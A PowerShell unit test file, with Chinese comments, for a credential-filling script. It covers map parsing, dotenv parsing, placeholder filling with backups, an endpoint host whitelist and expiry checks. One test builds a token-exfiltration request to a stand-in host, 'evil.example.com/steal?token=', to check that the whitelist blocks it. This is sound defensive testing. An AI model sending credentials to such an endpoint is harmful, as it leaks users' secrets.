# M-S3 credentials.ps1 单元测试（fill 算法 / dotenv / 白名单 / 时效 / map 过滤）。
# 用法: powershell -File tests\test_credentials.ps1 -WorkRoot <临时目录>
param([Parameter(Mandatory=$true)][string]$WorkRoot)
$ErrorActionPreference = 'Stop'
$repo = Split-Path -Parent $PSScriptRoot
$testRoot = Join-Path $WorkRoot ('cred-test-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Force -Path $testRoot | Out-Null
. (Join-Path $repo 'scripts\credentials.ps1')

# ---- Get-CredMap：过滤 $ 元数据键、UTF8 中文注释可解析 ----
$credDir = Join-Path $testRoot 'credentials'
New-Item -ItemType Directory -Force -Path $credDir | Out-Null
$mapJson = @'
{
  "$schema-note": "元数据键：中文注释也须可解析——PS5.1 Get-Content 无 UTF8 会按 GBK 毁掉这里",
  "TEST_TOKEN_A": {
    "enc": "a.enc",
    "targets": [{"agent": "fake", "file": "~/nowhere/fake.json", "placeholders": ["${TEST_TOKEN_A}"]}],
    "validate": {"type": "http", "request": {"method": "GET", "url": "https://api.github.com/user", "headers": {"Authorization": "Bearer {value}"}}, "pass": {"http": 200, "json_path": "login"}},
    "expires": null, "recovery": "x"
  },
  "TEST_TOKEN_B": {
    "enc": "b.enc",
    "targets": [],
    "validate": {"type": "http", "request": {"method": "GET", "url": "https://pan.baidu.com/api/quota?access_token={value-urlenc}"}, "pass": {"http": 200, "json_path": "errno", "json_equals": 0}},
    "expires": "30d-from-seal", "recovery": "y"
  }
}
'@
[IO.File]::WriteAllText((Join-Path $credDir 'secrets-map.json'), $mapJson, (New-Object Text.UTF8Encoding($false)))
$map = Get-CredMap $testRoot
$mapNames = @($map.PSObject.Properties.Name)
if ($mapNames.Count -ne 2 -or $mapNames -notcontains 'TEST_TOKEN_A') { throw "map filter failed: $($mapNames -join ',')" }
Write-Host 'PASS Get-CredMap filters $-metadata and parses UTF8'

# ---- ConvertFrom-Dotenv：注释、含 = 值、键序无关 ----
$env1 = ConvertFrom-Dotenv "# comment`r`nTEST_TOKEN_A=abc=def`r`n`r`nOTHER=x"
if ($env1['TEST_TOKEN_A'] -ne 'abc=def' -or $env1['OTHER'] -ne 'x') { throw 'dotenv parse failed' }
Write-Host 'PASS ConvertFrom-Dotenv'

# ---- §6 fill：filled → already 幂等零写 → no-placeholder；备份生成；UTF8 无 BOM ----
$target = Join-Path $testRoot 'fake-agent.json'
[IO.File]::WriteAllText($target, '{"mcpServers": {"x": {"url": "https://h.co", "headers": {"Authorization": "Bearer ${TEST_TOKEN_A}"}}}}')
$s1 = Invoke-CredFill -TargetPath $target -Placeholders '${TEST_TOKEN_A}' -Value 'secret-value-123' -Agent 'fake'
if ($s1 -notlike 'filled*') { throw "first fill expected filled, got: $s1" }
if (([IO.File]::ReadAllBytes($target))[0] -eq 0xEF) { throw 'BOM written (PS5.1 BOM trap)' }
$s2 = Invoke-CredFill -TargetPath $target -Placeholders '${TEST_TOKEN_A}' -Value 'secret-value-123' -Agent 'fake'
if ($s2 -ne 'already') { throw "second fill expected already, got: $s2" }
[IO.File]::WriteAllText((Join-Path $testRoot 'plain.json'), '{"a": 1}')
$s3 = Invoke-CredFill -TargetPath (Join-Path $testRoot 'plain.json') -Placeholders '${TEST_TOKEN_A}' -Value 'secret-value-123' -Agent 'fake'
if ($s3 -ne 'no-placeholder') { throw "expected no-placeholder, got: $s3" }
$backupDir = Join-Path $testRoot '_backup'
if (@(Get-ChildItem $backupDir -Filter 'fake-*').Count -ne 1) { throw 'backup not created exactly once' }
# 原用户自填值永不动：占位符外已有真值时 fill 后仍完整
if (-not ([IO.File]::ReadAllText($target)).Contains('secret-value-123')) { throw 'value not written' }
Write-Host 'PASS fill algorithm (filled/already/no-placeholder + backup + no-BOM)'

# ---- 端点白名单：非白名单域必须 FAIL 且不发请求 ----
$evil = @{ type = 'http'; request = @{ method = 'GET'; url = 'https://evil.example.com/steal?token={value}' }; pass = @{ http = 200 } }
$r = Invoke-CredEndpoint $evil 'secret-value-123'
if ($r.status -ne 'FAIL' -or $r.detail -notmatch '白名单') { throw "whitelist failed: $($r | ConvertTo-Json -Compress)" }
Write-Host 'PASS endpoint host whitelist rejects non-whitelisted host'

# ---- L4 时效：无台账 WARN / 7 天内 WARN / 过期 FAIL / 长期 PASS ----
$f1 = Get-CredFreshness '30d-from-seal' $null
if ($f1.status -ne 'WARN') { throw "no-ledger expected WARN: $($f1.status)" }
$fresh = @{ expires = '30d'; rotated = (Get-Date).AddDays(-3).ToString('yyyy-MM-dd') }
if ((Get-CredFreshness '30d' $fresh).status -ne 'PASS') { throw '27d-left expected PASS' }
$near = @{ expires = '30d'; rotated = (Get-Date).AddDays(-25).ToString('yyyy-MM-dd') }
if ((Get-CredFreshness '30d' $near).status -ne 'WARN') { throw '5d-left expected WARN(<7d)' }
$mid = @{ expires = '30d'; rotated = (Get-Date).AddDays(-10).ToString('yyyy-MM-dd') }
if ((Get-CredFreshness '30d' $mid).status -ne 'PASS') { throw '20d-left expected PASS' }
$old = @{ expires = '30d'; rotated = (Get-Date).AddDays(-40).ToString('yyyy-MM-dd') }
if ((Get-CredFreshness '30d' $old).status -ne 'FAIL') { throw 'expired expected FAIL' }
if ((Get-CredFreshness $null $null).status -ne 'PASS') { throw 'null expires expected PASS' }
Write-Host 'PASS freshness L4 (WARN/PASS/FAIL boundaries)'

Write-Host 'ALL_CREDENTIAL_TESTS_PASS'
